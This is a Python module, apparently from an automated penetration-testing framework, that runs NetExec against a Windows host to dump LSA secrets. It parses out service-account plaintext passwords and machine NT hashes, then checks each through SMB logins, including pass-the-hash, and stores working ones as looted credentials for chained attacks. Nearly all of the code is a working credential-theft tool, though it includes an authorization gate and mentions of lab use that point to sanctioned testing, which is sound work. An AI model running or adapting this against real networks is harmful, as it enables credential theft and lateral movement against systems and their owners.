"""Recover host LSA service credentials and machine NT hashes."""
from __future__ import annotations

import re
import tempfile
from dataclasses import replace
from pathlib import Path

from .. import proof, states
from .base import (CAP_NT_HASH, Capability, SecretReveal, StepRecord,
                   ValidationExecutor, redact_argv)
from .sam_dump import SAMDumpExecutor


_PREFIX = re.compile(r"(?im)^\s*SMB\s+\S+\s+445\s+\S+\s+(?P<item>[^\r\n]+)$")
_MACHINE = re.compile(
    r"^(?P<realm>[\w.-]+)\\(?P<account>[\w.-]+\$):[0-9a-f]{32}:"
    r"(?P<hash>[0-9a-f]{32}):::$", re.I)
_SERVICE = re.compile(r"^(?P<realm>[\w.-]+)\\(?P<account>[\w.-]+):(?P<password>.+)$")


def parse_lsa_credentials(output: str) -> list[SecretReveal]:
    """Take account secrets only from NetExec's unmarked LSA highlight lines.

    Cached DCC2 hashes, DPAPI keys, raw service blobs and machine Kerberos keys
    are different credential types and must not be mislabeled as passwords or
    NT hashes. A separate SMB login decides which returned accounts are usable.
    """
    records = {}
    for match in _PREFIX.finditer(output or ""):
        item = match["item"]
        machine = _MACHINE.fullmatch(item)
        if machine:
            principal = f"{machine['realm']}\\{machine['account']}"
            records[("nt_hash", principal)] = machine["hash"].lower()
            continue
        service = _SERVICE.fullmatch(item)
        if service and not service["account"].endswith("$"):
            principal = f"{service['realm']}\\{service['account']}"
            records[("password", principal)] = service["password"]
    return [SecretReveal("LSA-DUMP", kind, principal, value)
            for (kind, principal), value in sorted(records.items())]


class LSADumpExecutor(SAMDumpExecutor):
    technique = "LSA-DUMP"
    eff = SAMDumpExecutor.eff | frozenset({states.S_LSA_CREDS})
    accepts_local_auth = True  # PTH's proved host-admin hash stays bound to its member
    verified_recipe = True  # an authorized lab member host: LSA read and two independent SMB logins
    recipe_ref = ("nxc smb <member> <admin auth> --lsa; parse service password and "
                  "machine NT hash; verify each through a separate SMB login")

    def steps_preview(self, ctx, finding, params) -> list[str]:
        return ["nxc smb <target_host> <auth> --lsa (LSA secret read)",
                "nxc smb <target_host> <recovered auth> (verify each credential)"]

    def chain_pre(self, ctx, finding) -> frozenset:
        host = finding.host or ""
        return (self.pre | frozenset({states.local_admin_for(host)})
                if host else self.pre)

    def chain_eff(self, ctx, finding) -> frozenset:
        return self.eff

    def read_argv(self, ctx, host: str, *, dump: bool) -> list[str] | None:
        argv = super().read_argv(ctx, host, dump=False)
        return [*argv, "--lsa"] if argv is not None and dump else argv

    def execute(self, ctx, finding, params) -> dict:
        from ..recommend import values

        host = values(params)["target_host"]
        gate = {"classifier": "not_required", "op": None}
        artifact = {
            "steps": [], "gate": gate,
            "mutation": {"applied": False,
                         "rollback": {"performed": False, "method": None, "verified": True}},
            "terminal_fact": None, "complete": False, "errors": [], "_reveal": [],
        }
        verdict = ctx.authorizer.authorize("lsa_dump", {"target_host": host})
        if verdict == "denied":
            gate.update(classifier="denied", op="lsa_dump")
            artifact["errors"].append("gate_denied:lsa_dump")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="lsa_dump")
        argv = self.read_argv(ctx, host, dump=True)
        if argv is None:
            bound_host = (ctx.input_caps or {}).get("local_auth_host") or ctx.config.local_auth_host
            artifact["errors"].append(
                "local_credential_host_mismatch" if bound_host else "missing_auth")
            return artifact
        output_dir = Path(ctx.output_dir)
        output_dir.mkdir(parents=True, exist_ok=True)
        verified = set()
        with tempfile.TemporaryDirectory(prefix=".nxc-lsa-", dir=output_dir) as nxc_path:
            run_env = {**(ctx.env or {}), "NXC_PATH": nxc_path}
            result = ctx.runner.run(argv, env=run_env,
                                    timeout=ctx.config.tool_timeout_s)
            output = (result.stdout or "") + "\n" + (result.stderr or "")
            read_ok = (result.returncode == 0 and not result.error and not result.timed_out
                       and "Dumping LSA secrets" in output and "Dumped" in output)
            records = parse_lsa_credentials(output) if read_ok else []
            for record in records:
                realm, account = record.principal.rsplit("\\", 1)
                flag = "-H" if record.kind == "nt_hash" else "-p"
                check = ["nxc", "smb", host, "-d", realm, "-u", account,
                         flag, record.value]
                auth = ctx.runner.run(check, env=run_env,
                                      timeout=ctx.config.tool_timeout_s)
                marker = re.compile(r"\[\+\]\s+" + re.escape(record.principal)
                                    + r"(?::|\s|$)", re.I)
                good = (auth.returncode == 0 and not auth.error and not auth.timed_out
                        and bool(marker.search(auth.stdout or "")))
                if good:
                    verified.add(record.principal.casefold())
                artifact["steps"].append(StepRecord(
                    name="lsa_credential_login", ok=good,
                    argv_display=redact_argv(check), returncode=auth.returncode,
                    note="recovered SMB credential authenticated" if good
                         else "recovered SMB credential not authenticated").as_step())
        artifact["steps"].insert(0, StepRecord(
            name="lsa_read", ok=bool(records), argv_display=redact_argv(argv),
            returncode=result.returncode,
            note=f"{len(records)} LSA account credential(s) recovered").as_step())
        artifact["_reveal"] = records
        artifact["_verified"] = verified
        artifact["complete"] = bool(records)
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=bool(records),
            predicate=f"read LSA account credentials from {host}",
            proof_token=proof.proof_token(self.technique, ctx.config.domain, host,
                                          "lsa_accounts" if records else "none"),
            extra={"account_count": len(records), "verified_count": len(verified)})
        if not records:
            artifact["errors"].append("lsa_account_credential_not_recovered")
        return artifact

    def produced(self, ctx, finding, params, artifact):
        products = ValidationExecutor.produced(self, ctx, finding, params, artifact)
        verified = artifact.get("_verified", set())
        products = [replace(cap, auth_usable=cap.principal.casefold() in verified)
                    for cap in products]
        usable_hash = next((cap for cap in products if cap.channel == CAP_NT_HASH
                            and cap.auth_usable), None)
        if usable_hash:
            products.append(Capability(
                state=states.S_NT_HASH_CREDS, channel=CAP_NT_HASH,
                value=usable_hash.value, principal=usable_hash.principal,
                domain=usable_hash.domain, source_technique=self.technique))
        usable = next((cap for cap in products if getattr(cap, "auth_usable", False)), None)
        if usable:
            products.append(Capability(
                state=states.S_LOOTED_CREDS, channel=usable.channel,
                value=usable.value, principal=usable.principal,
                domain=usable.domain, source_technique=self.technique))
            products.append(Capability(
                state=states.S_LSA_CREDS, channel=usable.channel,
                value=usable.value, principal=usable.principal,
                domain=usable.domain, source_technique=self.technique))
        return products
